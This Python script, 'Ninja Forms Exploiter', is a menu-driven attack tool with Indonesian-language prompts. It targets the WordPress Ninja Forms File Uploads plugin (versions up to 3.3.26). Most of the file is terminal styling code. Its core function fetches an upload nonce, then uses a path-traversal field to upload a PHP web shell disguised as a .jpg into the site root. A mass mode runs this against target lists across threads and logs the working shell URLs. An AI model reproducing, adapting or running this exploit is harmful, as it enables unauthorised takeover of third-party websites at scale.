#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NINJA FORMS EXPLOITER
Terminal UI Edition — Monochrome Ink / single-accent theme.

UI redesign only. Exploit flow, endpoints, algorithms and result-file
format are intentionally unchanged.
"""

import requests
import re
import json
import random
import pathlib
import urllib3
import os
import sys
import time
import platform
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ============================================================
# 0. Terminal bootstrap (UTF-8 + ANSI capability detection)
# ============================================================
if os.name == "nt":
    os.system("chcp 65001 >nul 2>&1")

try:
    sys.stdout.reconfigure(encoding="utf-8")
    sys.stderr.reconfigure(encoding="utf-8")
    sys.stdin.reconfigure(encoding="utf-8")
except Exception:
    pass

ANSI_SUPPORTED = False
COLOR_DEPTH = 0          # 0 = none, 4 = 16-color, 8 = 256-color, 24 = truecolor


def _enable_windows_vt():
    """Enable Virtual Terminal Processing on modern Windows consoles."""
    try:
        import ctypes
        from ctypes import wintypes

        kernel32 = ctypes.windll.kernel32
        kernel32.GetStdHandle.restype = wintypes.HANDLE
        kernel32.GetStdHandle.argtypes = [wintypes.DWORD]
        kernel32.GetConsoleMode.argtypes = [wintypes.HANDLE, ctypes.POINTER(wintypes.DWORD)]
        kernel32.SetConsoleMode.argtypes = [wintypes.HANDLE, wintypes.DWORD]

        enabled = False
        for handle_id in (-11, -12):          # stdout, stderr
            handle = kernel32.GetStdHandle(handle_id)
            mode = wintypes.DWORD()
            if kernel32.GetConsoleMode(handle, ctypes.byref(mode)):
                if kernel32.SetConsoleMode(handle, mode.value | 0x0004):
                    enabled = True
        return enabled
    except Exception:
        return False


def _detect_color_depth():
    colorterm = os.environ.get("COLORTERM", "").lower()
    term = os.environ.get("TERM", "").lower()
    term_program = os.environ.get("TERM_PROGRAM", "").lower()

    if colorterm in ("truecolor", "24bit"):
        return 24
    if os.environ.get("WT_SESSION") or term_program in ("vscode", "iterm.app", "wezterm", "hyper"):
        return 24
    if "256color" in term:
        return 8
    if os.name == "nt":
        return 8
    return 8 if term else 4


def _detect_ansi():
    """Central ANSI gate: NO_COLOR, non-TTY and legacy consoles disable color."""
    global ANSI_SUPPORTED, COLOR_DEPTH

    force = os.environ.get("FORCE_COLOR", "").lower() in ("1", "true", "yes", "always", "force")

    if os.environ.get("NO_COLOR") is not None and not force:
        ANSI_SUPPORTED, COLOR_DEPTH = False, 0
        return

    try:
        is_tty = sys.stdout.isatty()
    except Exception:
        is_tty = False

    if not is_tty and not force:
        ANSI_SUPPORTED, COLOR_DEPTH = False, 0
        return

    if os.name == "nt":
        if not _enable_windows_vt() and not force:
            ANSI_SUPPORTED, COLOR_DEPTH = False, 0
            return

    if os.environ.get("TERM", "").lower() == "dumb" and not force:
        ANSI_SUPPORTED, COLOR_DEPTH = False, 0
        return

    ANSI_SUPPORTED = True
    COLOR_DEPTH = _detect_color_depth()


_detect_ansi()

# ============================================================
# 1. Centralized ANSI color system
# ============================================================
ANSI_RE = re.compile(r"\x1b\[[0-9;]*m")


def _xterm_to_rgb(code):
    """Convert xterm-256 index to RGB."""
    base = (
        (0, 0, 0), (128, 0, 0), (0, 128, 0), (128, 128, 0),
        (0, 0, 128), (128, 0, 128), (0, 128, 128), (192, 192, 192),
        (128, 128, 128), (255, 0, 0), (0, 255, 0), (255, 255, 0),
        (0, 0, 255), (255, 0, 255), (0, 255, 255), (255, 255, 255),
    )
    if code < 16:
        return base[code]
    if code < 232:
        code -= 16
        r = code // 36
        g = (code % 36) // 6
        b = code % 6
        steps = (0, 95, 135, 175, 215, 255)
        return steps[r], steps[g], steps[b]
    v = 8 + (code - 232) * 10
    return v, v, v


def _rgb_to_16(r, g, b, bg=False):
    """Nearest legacy 16-color SGR code."""
    _ANSI16_RGB = (
        (30, (0, 0, 0)),        (31, (128, 0, 0)),
        (32, (0, 128, 0)),      (33, (128, 128, 0)),
        (34, (0, 0, 128)),      (35, (128, 0, 128)),
        (36, (0, 128, 128)),    (37, (192, 192, 192)),
        (90, (128, 128, 128)),  (91, (255, 0, 0)),
        (92, (0, 255, 0)),      (93, (255, 255, 0)),
        (94, (0, 0, 255)),      (95, (255, 0, 255)),
        (96, (0, 255, 255)),    (97, (255, 255, 255)),
    )
    best = min(
        _ANSI16_RGB,
        key=lambda item: (item[1][0] - r) ** 2 + (item[1][1] - g) ** 2 + (item[1][2] - b) ** 2,
    )
    return best[0] + (10 if bg else 0)


def _rgb_to_256(r, g, b):
    if r == g == b:
        if r < 8:
            return 16
        if r > 248:
            return 231
        return round(((r - 8) / 247) * 24) + 232
    return 16 + 36 * round(r / 255 * 5) + 6 * round(g / 255 * 5) + round(b / 255 * 5)


def c256(code, bg=False):
    """xterm-256 color with graceful 16-color fallback."""
    if not ANSI_SUPPORTED:
        return ""
    code = max(0, min(255, int(code)))
    if COLOR_DEPTH >= 8:
        return "\033[{};5;{}m".format(48 if bg else 38, code)
    r, g, b = _xterm_to_rgb(code)
    return _sgr(_rgb_to_16(r, g, b, bg))


def rgb(r, g, b, bg=False):
    """Truecolor with automatic 256/16-color fallback."""
    if not ANSI_SUPPORTED:
        return ""
    r, g, b = (max(0, min(255, int(v))) for v in (r, g, b))
    if COLOR_DEPTH >= 24:
        return "\033[{};2;{};{};{}m".format(48 if bg else 38, r, g, b)
    if COLOR_DEPTH >= 8:
        return c256(_rgb_to_256(r, g, b), bg)
    return _sgr(_rgb_to_16(r, g, b, bg))


def _sgr(code):
    return "\033[{}m".format(code) if ANSI_SUPPORTED else ""


# ---- Core SGR attributes -----------------------------------
RESET     = _sgr("0")
BOLD      = _sgr("1")
DIM       = _sgr("2")
ITALIC    = _sgr("3")
UNDERLINE = _sgr("4")
REVERSE   = _sgr("7")

# ============================================================
# 2. Theme palette — INK / single amber accent
#    Five inks. One color does the talking; the rest is paper.
# ============================================================
INK      = c256(253)   # warm white   — primary text
INK_DIM  = c256(243)   # gray         — secondary text, URLs, error detail
INK_MUTE = c256(238)   # dark gray    — box borders, decoration
ACCENT   = c256(214)   # amber        — the only color: prompt, author, shell URL
GOOD     = c256(114)   # soft green   — success results only
BAD      = c256(174)   # soft red     — failure results only

WHITE = INK
GRAY  = INK_DIM

# Status color mapping (single source of truth)
STATUS_MAP = {
    "SUCCESS":   GOOD,
    "COMPLETED": GOOD,
    "ERROR":     BAD,
    "FAILED":    BAD,
    "CRITICAL":  BAD,
    "HIGH":      BAD,
    "WARNING":   ACCENT,
    "MEDIUM":    ACCENT,
    "INFO":      INK,
    "SCANNING":  INK,
    "LOW":       GOOD,
}

APP_NAME    = "NINJA FORMS EXPLOITER"
APP_VERSION = "v2.1.0"
APP_AUTHOR  = "BstnHxr1337"
APP_CONTACT = "https://t.me/BastianHxr13"
APP_DESC    = "Ninja Forms File Uploads - Exploit & Mass Scanner"

# Gradient ramps — truecolor anchors; rgb() handles fallback per depth.
LOGO_STOPS = ((122, 74, 14), (216, 140, 28), (255, 190, 60), (255, 228, 160))
EDGE_STOPS = ((56, 48, 40), (96, 80, 58), (56, 48, 40))
RULE_STOPS = ((44, 38, 32), (170, 126, 46), (44, 38, 32))
GREEN_STOPS = ((18, 82, 48), (60, 180, 110), (134, 236, 168))

# ============================================================
# 3. Text helpers
# ============================================================
def ink(text, tone=INK):
    return f"{tone}{text}{RESET}" if ANSI_SUPPORTED else str(text)


def _visible_len(text):
    return len(ANSI_RE.sub("", text))


def _truncate(text, width):
    """ANSI-aware truncation."""
    if _visible_len(text) <= width:
        return text
    if width <= 1:
        return "…"[:max(width, 0)]
    out, visible, i = [], 0, 0
    while i < len(text) and visible < width - 1:
        match = ANSI_RE.match(text, i)
        if match:
            out.append(match.group(0))
            i = match.end()
            continue
        out.append(text[i])
        visible += 1
        i += 1
    out.append("…")
    if ANSI_SUPPORTED:
        out.append(RESET)
    return "".join(out)


def _fit(text, width, align="left"):
    """Pad / truncate text to an exact visible width."""
    text = "" if text is None else str(text)
    if width <= 0:
        return ""
    if _visible_len(text) > width:
        text = _truncate(text, width)
    pad = max(width - _visible_len(text), 0)
    tail = RESET if ANSI_SUPPORTED else ""
    if align == "right":
        return " " * pad + text
    if align == "center":
        left = pad // 2
        return " " * left + text + tail + " " * (pad - left)
    return text + tail + " " * pad


# ============================================================
# 4. Layout primitives — gradient rules, quiet boxes with
#    amber corners
# ============================================================
WIDTH = 68
INDENT = "  "
PRINT_LOCK = threading.Lock()


def _mix_ramp(stops, steps):
    """Interpolate between RGB anchor stops into `steps` colors."""
    if steps <= 1:
        return [stops[0]]
    out = []
    for i in range(steps):
        t = i / (steps - 1) * (len(stops) - 1)
        a = min(int(t), len(stops) - 2)
        f = t - a
        lo, hi = stops[a], stops[a + 1]
        out.append(tuple(int(round(x + (y - x) * f)) for x, y in zip(lo, hi)))
    return out


def _grad_span(width, stops, char="─"):
    """A span of `char` painted with a gradient; plain repeat without ANSI."""
    width = max(int(width), 0)
    if not ANSI_SUPPORTED or width == 0:
        return char * width
    return "".join(rgb(*c) + char for c in _mix_ramp(stops, width)) + RESET


def tprint(*args, **kwargs):
    with PRINT_LOCK:
        print(*args, **kwargs)


def clear():
    if ANSI_SUPPORTED:
        sys.stdout.write("\033[2J\033[H")
        sys.stdout.flush()
        return
    try:
        if not sys.stdout.isatty():
            return
    except Exception:
        return
    os.system("cls" if os.name == "nt" else "clear")


def _ts():
    return f"{DIM}[{time.strftime('%H:%M:%S')}]{RESET}"


def rule(char="─"):
    print(INDENT + _grad_span(WIDTH, RULE_STOPS, char))


def _box_edge(left, right):
    """Rounded gradient frame line with amber corners."""
    body = _grad_span(WIDTH - 2, EDGE_STOPS)
    return f"{INDENT}{ACCENT}{BOLD}{left}{RESET}{body}{ACCENT}{BOLD}{right}{RESET}"


def box_top():
    print(_box_edge("╭", "╮"))


def box_bottom():
    print(_box_edge("╰", "╯"))


def inner_rule():
    """Quiet gradient divider used inside boxes."""
    return _grad_span(WIDTH - 4, EDGE_STOPS)


def box_line(text="", align="left"):
    inner = WIDTH - 4
    text = _fit(text, inner, align)
    b = f"{INK_MUTE}│{RESET}"
    print(f"{INDENT}{b} {text} {b}")


def panel(title, items):
    box_top()
    box_line(f"{INK}{BOLD}{title}{RESET}", align="center")
    box_line(inner_rule())
    for key, value in items:
        box_line(f"{INK_DIM}{_fit(str(key), 15)}{RESET} {INK}{value}{RESET}")
    box_bottom()


def table(headers, rows, title=None):
    """ANSI-aware box table with auto-sized columns."""
    inner = WIDTH - 4
    gap = "  "
    n = len(headers)
    rows = [[str(cell) for cell in row] for row in rows]

    widths = []
    for i, header in enumerate(headers):
        width = _visible_len(str(header))
        for row in rows:
            if i < len(row):
                width = max(width, _visible_len(row[i]))
        widths.append(max(width, 4))

    available = inner - len(gap) * (n - 1)
    while sum(widths) > available:
        idx = max(range(n), key=lambda i: widths[i])
        if widths[idx] <= 6:
            break
        widths[idx] -= 1

    leftover = inner - (sum(widths) + len(gap) * (n - 1))
    if leftover > 0:
        widths[-1] += leftover

    box_top()
    if title:
        box_line(f"{INK}{BOLD}{title}{RESET}", align="center")
        box_line(inner_rule())

    head = "".join(
        _fit(str(headers[i]), widths[i], "left") + (gap if i < n - 1 else "")
        for i in range(n)
    )
    box_line(f"{INK_DIM}{BOLD}{head}{RESET}")
    box_line(inner_rule())

    for row in rows:
        cells = [
            _fit(row[i] if i < len(row) else "", widths[i], "left")
            for i in range(n)
        ]
        box_line(f"{INK}{gap.join(cells)}{RESET}")

    box_bottom()


def section_header(title, subtitle=""):
    print()
    line = INDENT + f"{ACCENT}{BOLD}›{RESET} {INK}{BOLD}{title.upper()}{RESET}"
    if subtitle:
        line += f"  {INK_MUTE}·{RESET}  {INK_DIM}{subtitle}{RESET}"
    print(line)
    rule()


def footer(note=""):
    print()
    rule("·")
    left = (f"{INK_DIM}{APP_NAME} {APP_VERSION}{RESET}{INK_MUTE} · {RESET}"
            f"{INK_DIM}{APP_AUTHOR}{RESET}")
    right = f"{INK_DIM}{time.strftime('%H:%M:%S')} · {platform.system()}{RESET}"
    padding = max(WIDTH - _visible_len(left) - _visible_len(right) + 2, 1)
    print(INDENT + left + " " * padding + right)
    if note:
        print(INDENT + f"{INK_DIM}{note}{RESET}")


# ============================================================
# 5. ASCII banner — diagonal amber gradient, embers rising to
#    a white-hot crest at the top-right
# ============================================================
LOGO_LINES = [
    " ██████╗  █████╗ ███████╗████████╗██╗ █████╗ ███╗   ██╗",
    " ██╔══██╗██╔══██╗██╔════╝╚══██╔══╝██║██╔══██╗████╗  ██║",
    " ██████╔╝███████║███████╗   ██║   ██║███████║██╔██╗ ██║",
    " ██╔══██╗██╔══██║╚════██║   ██║   ██║██╔══██║██║╚██╗██║",
    " ██████╔╝██║  ██║███████║   ██║   ██║██║  ██║██║ ╚████║",
    " ╚═════╝ ╚═╝  ╚═╝╚══════╝   ╚═╝   ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝",
]


def _logo_render():
    """Per-character diagonal gradient over the amber stops: column index
    drives the sweep toward the bright crest, row offset pulls the bottom
    down into embers. Rendered lazily — ANSI state must be final before
    tones are baked in."""
    rows = len(LOGO_LINES)
    cols = max(len(line) for line in LOGO_LINES)
    ramp = _mix_ramp(LOGO_STOPS, cols + rows)
    out = []
    for r, line in enumerate(LOGO_LINES):
        parts = []
        lift = rows - 1 - r                  # top row burns hottest
        for i, ch in enumerate(line):
            color = ramp[min(i + lift, len(ramp) - 1)]
            parts.append(rgb(*color) + ch)
        out.append("".join(parts) + RESET)
    return out


def banner():
    clear()
    print()
    print(INDENT + _grad_span(WIDTH, RULE_STOPS))
    print()

    logo_width = max(_visible_len(line) for line in LOGO_LINES)
    pad = " " * (len(INDENT) + max((WIDTH - logo_width) // 2, 0))
    for line in _logo_render():
        print(pad + f"{BOLD}{line}{RESET}")
    print()

    box_top()
    box_line(
        f"{ACCENT}◆{RESET}  {INK}{BOLD}{APP_NAME}{RESET}  {ACCENT}◆{RESET}",
        align="center",
    )
    box_line(f"{INK_DIM}CYBER SECURITY RESEARCH TOOLKIT{RESET}", align="center")
    box_line(inner_rule())
    box_line(
        f"{INK_DIM}Author{RESET}  {ACCENT}{APP_AUTHOR}{RESET}    "
        f"{INK_DIM}Version{RESET}  {INK}{APP_VERSION}{RESET}"
    )
    box_line(f"{INK_DIM}Contact{RESET} {INK_DIM}{APP_CONTACT}{RESET}")
    box_line(f"{INK_MUTE}{APP_DESC}{RESET}")
    box_bottom()
    print(INDENT + f"{c256(236)}{'▄' * (WIDTH - 2)}{RESET}")
    print()


# ============================================================
# 6. Notifications / status / prompt — typographic symbols
# ============================================================
_SYMBOLS = {
    "INFO":     "›",
    "SUCCESS":  "✓",
    "ERROR":    "✗",
    "WARNING":  "!",
    "TIP":      "$",
    "SCANNING": "→",
}

_LABEL_WIDTH = 8                     # every level chip pads to the same column


def _chip(level):
    """Bracketed level tag, padded so all rows align in the scan log."""
    tone = STATUS_MAP.get(level, INK_DIM)
    return (f"{INK_MUTE}[{RESET}{tone}{BOLD}{level:<{_LABEL_WIDTH}}{RESET}"
            f"{INK_MUTE}]{RESET}")


def _notify(level, symbol, msg, tone):
    sym = f"{tone}{BOLD}{symbol}{RESET}"
    print(f"  {_ts()} {sym} {_chip(level)} {tone}{msg}{RESET}")


def info(msg):
    _notify("INFO", _SYMBOLS["INFO"], msg, INK_DIM)


def success(msg):
    _notify("SUCCESS", _SYMBOLS["SUCCESS"], msg, GOOD)


def error(msg):
    _notify("ERROR", _SYMBOLS["ERROR"], msg, BAD)


def warn(msg):
    _notify("WARNING", _SYMBOLS["WARNING"], msg, ACCENT)


def tip(msg):
    _notify("TIP", _SYMBOLS["TIP"], msg, INK_DIM)


def status_tag(status):
    return _chip(status.upper())


def scan_status(msg, extra=""):
    line = f"  {_ts()} {status_tag('SCANNING')} {INK}{msg}{RESET}"
    if extra:
        line += f" {INK_DIM}{extra}{RESET}"
    print(line)


def result_counter(ok, failed, total=None):
    """Format sesuai konsep: [✓ok/✗fail/!total] — hijau / merah / putih."""
    slash = f"{INK_MUTE}/{RESET}"
    counter = (
        f"{GOOD}{BOLD}✓{ok:>3}{RESET}{slash}"
        f"{BAD}{BOLD}✗{failed:>3}{RESET}"
    )
    if total is not None:
        counter += f"{slash}{INK}{BOLD}!{total:>3}{RESET}"
    return f"{INK_MUTE}[{RESET}{counter}{INK_MUTE}]{RESET}"


def prompt(label, default=""):
    suffix = (f" {INK_MUTE}·{RESET} {INK_DIM}{default}{RESET}"
              if default else "")
    arrow = f"{ACCENT}{BOLD}❯{RESET}"
    return input(f"  {arrow} {INK}{BOLD}{label}{RESET}{suffix} "
                 f"{INK_MUTE}▸{RESET} ").strip()


# ============================================================
# 7. Progress bar / live statistics / spinner
# ============================================================
def progress_bar(done, total, width=24):
    frac = min(done / total, 1.0) if total else 0.0
    filled = int(round(width * frac))
    # soft green gradient over a gray track; amber carries the percentage
    if filled:
        ramp = _mix_ramp(GREEN_STOPS, filled)
        block = "".join(rgb(*c) + "▰" for c in ramp) + RESET
    else:
        block = ""
    empty = f"{INK_MUTE}{'▱' * (width - filled)}{RESET}"
    return block + empty


def live_stats(done, total, ok, failed, elapsed=None):
    pct = int(round(done / total * 100)) if total else 0
    parts = [
        progress_bar(done, total, 18),
        f"{ACCENT}{BOLD}{pct:>3}%{RESET}",
        result_counter(ok, failed, total),
        f"{INK}{BOLD}{done:>4}{RESET}{INK_MUTE}/{RESET}{INK_DIM}{total}{RESET}",
    ]
    if elapsed:
        rate = done / elapsed if elapsed > 0 else 0.0
        parts.append(f"{INK_DIM}{rate:.1f}/s{RESET}")
        if done < total and rate > 0:
            parts.append(f"{INK_DIM}eta {((total - done) / rate):.0f}s{RESET}")
    return "  ".join(parts)


class Spinner:
    FRAMES = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]

    def __init__(self, msg):
        self.msg = msg
        self.stop = False
        self.thread = None
        self.start = 0.0

    def _spin(self):
        if not ANSI_SUPPORTED:
            with PRINT_LOCK:
                print(f"  {INK_DIM}{self.msg}...{RESET}")
            return

        i = 0
        self.start = time.time()
        n = len(self.FRAMES)
        ring = _mix_ramp(LOGO_STOPS, n)       # amber sweep across the frames
        while not self.stop:
            frame = self.FRAMES[i % n]
            tone = f"{rgb(*ring[i % n])}{BOLD}"
            elapsed = time.time() - self.start
            with PRINT_LOCK:
                sys.stdout.write(
                    "\r\033[K"
                    f"  {tone}{frame}{RESET} "
                    f"{INK}{self.msg}{RESET} "
                    f"{INK_MUTE}›{RESET} "
                    f"{ACCENT}{elapsed:.1f}s{RESET}"
                )
                sys.stdout.flush()
            time.sleep(0.08)
            i += 1

        with PRINT_LOCK:
            sys.stdout.write("\r\033[K")
            sys.stdout.flush()

    def __enter__(self):
        self.thread = threading.Thread(target=self._spin, daemon=True)
        self.thread.start()
        return self

    def __exit__(self, *exc):
        self.stop = True
        if self.thread:
            self.thread.join()


# ============================================================
# 8. Core exploit (UNCHANGED)
# ============================================================
def exploit_core(target_url, form_id, field_id, file_path, timeout=20):
    target_url = (target_url or "").strip()
    # Samakan dengan 1.py: normalisasi URL
    if target_url and not target_url.startswith("http"):
        target_url = "http://" + target_url
    target_url = target_url.rstrip("/")
    if not target_url:
        return {"ok": False, "target": target_url, "error": "empty target"}
    ajax_url = f"{target_url}/wp-admin/admin-ajax.php"
    filename = os.path.basename(file_path)

    # Samakan dengan x.py
    if not field_id:
        field_id = "35"
    if not form_id:
        form_id = field_id

    param_traversal = filename.replace(".", "_")

    headers = {
        "X-Requested-With": "XMLHttpRequest",
        "User-Agent": "Mozilla/5.0",
    }
    try:
        # Langkah 1: ambil nonce (seperti x.py)
        nonce_payload = {
            "action": "nf_fu_get_new_nonce",
            "field_id": field_id,
            "form_id": form_id,
        }

        r_nonce = requests.post(ajax_url, data=nonce_payload, headers=headers, verify=False, timeout=10)
        res_text = r_nonce.text
        match = re.search(r"(\{.*\})", res_text)
        if not match:
            return {"ok": False, "target": target_url, "error": "no nonce json", "status": r_nonce.status_code, "body": res_text}
        try:
            nonce_json = json.loads(match.group(1))
        except Exception:
            return {"ok": False, "target": target_url, "error": "invalid nonce json", "status": r_nonce.status_code, "body": res_text}

        nonce = nonce_json.get("data", {}).get("nonce")
        if not nonce:
            return {"ok": False, "target": target_url, "error": "no nonce", "status": r_nonce.status_code, "body": res_text}

        # Langkah 2: upload (seperti x.py)
        with open(file_path, "rb") as f:
            file_bytes = f.read()

        files = {
            f"files-{field_id}[]": (filename, file_bytes, "application/octet-stream")
        }
        data = {
            "action": "nf_fu_upload",
            "nonce": nonce,
            "form_id": form_id,
            "field_id": field_id,
            param_traversal: f"../../../../{filename.replace('.jpg', '')}",
        }

        response = requests.post(ajax_url, data=data, files=files, headers=headers, verify=False, timeout=15)

        if '"error":0' in response.text:
            shell_name = filename.replace(".jpg", "")
            shell_url = f"{target_url}/{shell_name}"
            return {"ok": True, "target": target_url, "shell_url": shell_url, "status": response.status_code, "body": response.text}
        return {"ok": False, "target": target_url, "error": "upload failed", "status": response.status_code, "body": response.text}
    except Exception as e:
        return {"ok": False, "target": target_url, "error": str(e)}


def verify_shell(shell_url, timeout=15):
    """Pastikan shell benar-benar terupload/terakses sebelum disimpan."""
    try:
        r = requests.get(shell_url, headers={"User-Agent": "Mozilla/5.0"}, verify=False, timeout=timeout)
        return r.status_code == 200
    except Exception:
        return False


# ============================================================
# 9. Single mode
# ============================================================
def run_single():
    banner()
    section_header("single target mode", "one shot exploitation")

    target_url = prompt("Target URL (e.g., https://site.com)").rstrip("/")
    form_id = prompt("Form ID")
    field_id = prompt("Field ID")
    file_path = prompt("Path File Lokal (e.g., shell.php.jpg)")

    if not os.path.exists(file_path):
        error("File lokal tidak ditemukan!")
        footer()
        return

    info(f"Target: {target_url}")

    with Spinner("Menjalankan exploit..."):
        result = exploit_core(target_url, form_id, field_id, file_path)

    print()
    if result.get("ok"):
        shell_url = result["shell_url"]
        success("Exploit berhasil!")
        body = (result.get("body") or "").strip()
        if len(body) > 48:
            body = body[:48] + "…"
        table(
            ["FIELD", "VALUE"],
            [
                ["Target", target_url],
                ["Status Code", str(result.get("status"))],
                ["Response", body or "-"],
                ["Shell URL", shell_url],
            ],
            title="HASIL UPLOAD",
        )
        print()
        print(INDENT + f"{GOOD}{BOLD}→ SHELL URL{RESET}")
        print(INDENT + f"{ACCENT}{shell_url}{RESET}")
    else:
        error(f"Upload gagal: {result.get('error')}")
        print()
        items = []
        if result.get("status"):
            items.append(["Status Code", str(result.get("status"))])
        body = (result.get("body") or "").strip()
        if body:
            if len(body) > 48:
                body = body[:48] + "…"
            items.append(["Response", body])
        if items:
            table(["FIELD", "VALUE"], items, title="DETAIL GAGAL")
        tip("Pastikan target menggunakan Ninja Forms File Uploads <= 3.3.26.")

    footer()
    print()


# ============================================================
# 10. Mass mode
# ============================================================
def run_mass():
    banner()
    section_header("mass target mode", "batch exploitation")

    targets_file = prompt("Target List (txt)", "targets.txt")
    if not os.path.exists(targets_file):
        error("File target tidak ditemukan!")
        footer()
        return
    with open(targets_file, "r", encoding="utf-8") as f:
        targets = [ln.strip() for ln in f if ln.strip()]
    if not targets:
        error("Daftar target kosong!")
        footer()
        return

    form_id = prompt("Form ID")
    field_id = prompt("Field ID")
    file_path = prompt("Path File (e.g., shell.php.jpg)", "shell.php.jpg")
    if not os.path.exists(file_path):
        error("File payload tidak ditemukan!")
        footer()
        return

    try:
        threads = int(prompt("Threads", "5") or "5")
    except ValueError:
        threads = 5
    if threads < 1:
        threads = 1

    result_file = prompt("File hasil", "mass_success.txt")

    print()
    panel(
        "KONFIGURASI MASS",
        [
            ("Total targets", str(len(targets))),
            ("Threads", str(threads)),
            ("File hasil", result_file),
        ],
    )
    print()

    # reset result file
    try:
        open(result_file, "w", encoding="utf-8").close()
    except Exception:
        pass

    result_lock = threading.Lock()
    success_count = {"n": 0}
    fail_count = {"n": 0}
    done_count = {"n": 0}
    total = len(targets)
    started = time.time()

    scan_status("Mass scan dimulai", f"{total} target · {threads} threads")
    print()

    def worker(t):
        nonlocal success_count, fail_count, done_count
        res = exploit_core(t, form_id, field_id, file_path, 20)
        with result_lock:
            done_count["n"] += 1
            dn = done_count["n"]
            elapsed = time.time() - started
            if res.get("ok"):
                shell_url = res["shell_url"]
                # Verifikasi shell benar-benar terupload sebelum disimpan
                success_count["n"] += 1
                tprint(f"  {_ts()} {status_tag('SUCCESS')} {INK}{res['target']}{RESET}")
                tprint(f"      {INK_DIM}↳{RESET} {ACCENT}{shell_url}{RESET}")
                try:
                    with open(result_file, "a", encoding="utf-8") as rf:
                        rf.write(f"[+] SUCCESS: {shell_url}\n")
                except Exception:
                    pass
            else:
                fail_count["n"] += 1
                tprint(
                    f"  {_ts()} {status_tag('ERROR')} {INK}{res['target']}{RESET} "
                    f"{INK_DIM}({res.get('error')}){RESET}"
                )
            # live progress + counters
            tprint(
                f"  {live_stats(dn, total, success_count['n'], fail_count['n'], elapsed)}"
            )
        return res

    with ThreadPoolExecutor(max_workers=threads) as executor:
        futures = [executor.submit(worker, t) for t in targets]
        for _ in as_completed(futures):
            pass

    elapsed = time.time() - started
    print()
    palette = GOOD if success_count["n"] else BAD
    table(
        ["METRIC", "VALUE"],
        [
            ["Total", str(total)],
            ["Success", str(success_count["n"])],
            ["Failed", str(fail_count["n"])],
            ["Hasil", result_file],
        ],
        title="RINGKASAN MASS",
    )
    print()
    print(INDENT + f"{INK_DIM}Durasi{RESET}  {INK}{BOLD}{elapsed:.1f}s{RESET}   "
          + result_counter(success_count["n"], fail_count["n"], total))
    footer()
    print()


# ============================================================
# 11. Main menu
# ============================================================
def main_menu():
    entries = [
        ("1", "Single Target", "exploit satu URL langsung"),
        ("2", "Mass Target", "serang banyak target dari file"),
    ]

    while True:
        banner()
        section_header("main menu", "pilih operasi")

        box_top()
        for num, name, desc in entries:
            line = (
                f"{ACCENT}{BOLD}[{num}]{RESET}  "
                f"{INK}{BOLD}{name:<16}{RESET} {INK_DIM}{desc}{RESET}"
            )
            box_line(line)
        box_line(inner_rule())
        box_line(
            f"{BAD}{BOLD}[0]{RESET}  {INK_DIM}{'Exit':<16}{RESET} {INK_DIM}tutup tools{RESET}"
        )
        box_bottom()

        choice = prompt("Pilih menu")
        if choice == "1":
            run_single()
            _pause()
        elif choice == "2":
            run_mass()
            _pause()
        elif choice in ("0", "q", "exit", "quit"):
            print()
            print(INDENT + f"{INK_DIM}Sampai jumpa.{RESET}")
            print()
            break
        else:
            error("Pilihan tidak valid.")
            time.sleep(1)


def _pause():
    print()
    try:
        input(f"  {INK_DIM}Tekan Enter untuk kembali ke menu…{RESET}")
    except (EOFError, KeyboardInterrupt):
        pass


if __name__ == "__main__":
    try:
        main_menu()
    except KeyboardInterrupt:
        print()
        warn("Dibatalkan oleh user.")
    print()
